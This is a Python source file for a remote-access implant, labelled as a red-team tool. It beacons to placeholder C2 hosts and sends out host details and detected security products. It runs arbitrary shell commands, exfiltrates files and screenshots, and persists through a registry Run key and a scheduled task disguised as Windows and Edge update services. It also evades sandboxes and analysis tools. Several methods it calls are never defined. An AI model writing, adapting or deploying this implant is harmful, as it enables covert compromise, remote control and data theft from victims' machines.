#!/usr/bin/env python3
"""
Advanced Implant - Realistic Red Team Capabilities
FOR AUTHORIZED TESTING ONLY
"""

import socket
import ssl
import json
import time
import random
import platform
import subprocess
import os
import sys
import base64
import winreg  # Windows registry for persistence
import psutil

class AdvancedImplant:
    def __init__(self):
        self.c2_hosts = [
            'c2-server.yourdomain.com',  # Primary
            'backup-c2.yourdomain.com',  # Fallback
            'localhost'  # Local testing
        ]
        self.current_c2 = 0
        self.port = 443
        self.agent_id = self.generate_stealth_id()
        self.beacon_interval = 300  # 5 minutes for realism
        self.jitter = 0.3
        
        # Anti-analysis
        self.sandbox_detected = self.detect_sandbox()
        
        if not self.sandbox_detected:
            self.establish_persistence()
    
    def detect_sandbox(self):
        """Check for analysis environment"""
        checks = [
            self.check_process_list(),
            self.check_disk_size(),
            self.check_runtime(),
            self.check_debugger()
        ]
        return any(checks)
    
    def check_process_list(self):
        """Look for analysis tools"""
        analysis_tools = [
            'wireshark', 'procmon', 'processhacker', 'ollydbg',
            'idaq', 'windbg', 'vmware', 'vbox', 'xenservice'
        ]
        try:
            for proc in psutil.process_iter(['name']):
                if any(tool in proc.info['name'].lower() for tool in analysis_tools):
                    return True
        except:
            pass
        return False
    
    def establish_persistence(self):
        """Install persistence mechanism"""
        try:
            if platform.system() == "Windows":
                # Registry run key
                key = winreg.HKEY_CURRENT_USER
                subkey = "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
                with winreg.OpenKey(key, subkey, 0, winreg.KEY_SET_VALUE) as reg_key:
                    winreg.SetValueEx(reg_key, "WindowsUpdateService", 0, winreg.REG_SZ, sys.executable)
                print("[+] Persistence established via Registry")
                
                # Scheduled task
                task_cmd = f'schtasks /create /tn "MicrosoftEdgeUpdate" /tr "{sys.executable}" /sc hourly /f'
                subprocess.run(task_cmd, shell=True, capture_output=True)
                
        except Exception as e:
            print(f"[-] Persistence failed: {e}")
    
    def generate_stealth_id(self):
        """Generate ID that blends with system"""
        hostname = platform.node()
        mac = self.get_mac_address()
        return base64.b64encode(f"{hostname}:{mac}".encode()).decode()[:12]
    
    def get_mac_address(self):
        """Get MAC address for fingerprinting"""
        try:
            import uuid
            return ':'.join(['{:02x}'.format((uuid.getnode() >> elements) & 0xff) 
                           for elements in range(0,8*6,8)][::-1])
        except:
            return "unknown"
    
    def execute_advanced_command(self, command_data):
        """Execute commands with advanced capabilities"""
        cmd_type = command_data.get('type', 'shell')
        
        if cmd_type == 'shell':
            return self.execute_shell_command(command_data)
        elif cmd_type == 'download':
            return self.download_file(command_data.get('path'))
        elif cmd_type == 'upload':
            return self.upload_file(command_data.get('data'), command_data.get('path'))
        elif cmd_type == 'screenshot':
            return self.take_screenshot()
        elif cmd_type == 'keylog':
            return self.start_keylogger()
        else:
            return {'success': False, 'error': 'Unknown command type'}
    
    def execute_shell_command(self, command_data):
        """Execute shell commands"""
        try:
            cmd = command_data.get('cmd', '')
            
            # Handle special commands
            if cmd == '::process_list':
                processes = []
                for proc in psutil.process_iter(['pid', 'name', 'username']):
                    try:
                        processes.append(proc.info)
                    except (psutil.NoSuchProcess, psutil.AccessDenied):
                        pass
                return {'success': True, 'output': str(processes[:20])}
            
            elif cmd == '::system_info':
                info = {
                    'hostname': platform.node(),
                    'os': platform.platform(),
                    'architecture': platform.architecture()[0],
                    'processor': platform.processor(),
                    'memory': psutil.virtual_memory()._asdict(),
                    'disk': psutil.disk_usage('/')._asdict()
                }
                return {'success': True, 'output': str(info)}
            
            # Regular command execution
            result = subprocess.run(
                cmd, 
                shell=True, 
                capture_output=True, 
                text=True,
                timeout=30
            )
            
            return {
                'success': True,
                'output': result.stdout,
                'error': result.stderr,
                'return_code': result.returncode
            }
            
        except Exception as e:
            return {'success': False, 'error': str(e)}
    
    def download_file(self, file_path):
        """Download file from target"""
        try:
            with open(file_path, 'rb') as f:
                file_data = f.read()
            return {
                'success': True,
                'file_data': base64.b64encode(file_data).decode(),
                'file_name': os.path.basename(file_path)
            }
        except Exception as e:
            return {'success': False, 'error': str(e)}
    
    def upload_file(self, file_data, file_path):
        """Upload file to target"""
        try:
            decoded_data = base64.b64decode(file_data)
            with open(file_path, 'wb') as f:
                f.write(decoded_data)
            return {'success': True, 'message': f'File uploaded to {file_path}'}
        except Exception as e:
            return {'success': False, 'error': str(e)}
    
    def take_screenshot(self):
        """Capture screenshot"""
        try:
            from PIL import ImageGrab
            screenshot = ImageGrab.grab()
            screenshot.save('screenshot.png')
            with open('screenshot.png', 'rb') as f:
                img_data = f.read()
            os.remove('screenshot.png')
            return {
                'success': True, 
                'screenshot': base64.b64encode(img_data).decode()
            }
        except Exception as e:
            return {'success': False, 'error': str(e)}
    
    def connect_to_c2(self):
        """Establish connection with fallback"""
        max_attempts = len(self.c2_hosts)
        
        for attempt in range(max_attempts):
            try:
                host = self.c2_hosts[self.current_c2]
                
                context = ssl.create_default_context()
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
                
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                ssl_sock = context.wrap_socket(sock, server_hostname=host)
                ssl_sock.settimeout(30)
                ssl_sock.connect((host, self.port))
                
                return ssl_sock
                
            except Exception as e:
                print(f"[-] Failed to connect to {self.c2_hosts[self.current_c2]}: {e}")
                self.current_c2 = (self.current_c2 + 1) % len(self.c2_hosts)
        
        return None
    
    def beacon(self):
        """Advanced beaconing with evasion"""
        if self.sandbox_detected:
            print("[-] Sandbox detected - exiting")
            return
        
        while True:
            try:
                sock = self.connect_to_c2()
                if not sock:
                    raise ConnectionError("All C2 servers unavailable")
                
                # Send system information
                system_info = {
                    'agent_id': self.agent_id,
                    'hostname': platform.node(),
                    'os': platform.platform(),
                    'privileges': self.check_privileges(),
                    'defenses': self.detect_security_products(),
                    'timestamp': time.time()
                }
                
                sock.send(json.dumps(system_info).encode())
                print(f"[+] Connected to C2 - Agent: {self.agent_id}")
                
                # Command loop
                while True:
                    data = sock.recv(8192)  # Larger buffer for file transfers
                    if not data:
                        break
                    
                    command = json.loads(data.decode())
                    result = self.execute_advanced_command(command)
                    
                    sock.send(json.dumps(result).encode())
                
                sock.close()
                
            except Exception as e:
                print(f"[-] Beacon error: {e}")
            
            # Evasion: random sleep with jitter
            sleep_time = self.beacon_interval * (1 + random.uniform(-self.jitter, self.jitter))
            time.sleep(sleep_time)
    
    def check_privileges(self):
        """Check if running with elevated privileges"""
        try:
            if platform.system() == "Windows":
                import ctypes
                return ctypes.windll.shell32.IsUserAnAdmin() != 0
            else:
                return os.geteuid() == 0
        except:
            return False
    
    def detect_security_products(self):
        """Detect security software"""
        security_products = []
        try:
            # Check for common AV/EDR processes
            security_processes = [
                'msmpeng', 'defender', 'crowdstrike', 'carbonblack',
                'sentinel', 'mcafee', 'symantec', 'kaspersky'
            ]
            
            for proc in psutil.process_iter(['name']):
                if any(product in proc.info['name'].lower() for product in security_processes):
                    security_products.append(proc.info['name'])
                    
        except:
            pass
        
        return security_products

if __name__ == "__main__":
    # Install required packages if missing
    try:
        import psutil
        from PIL import ImageGrab
    except ImportError:
        print("Installing required packages...")
        subprocess.run([sys.executable, "-m", "pip", "install", "psutil", "pillow"])
        import psutil
        from PIL import ImageGrab
    
    implant = AdvancedImplant()
    implant.beacon()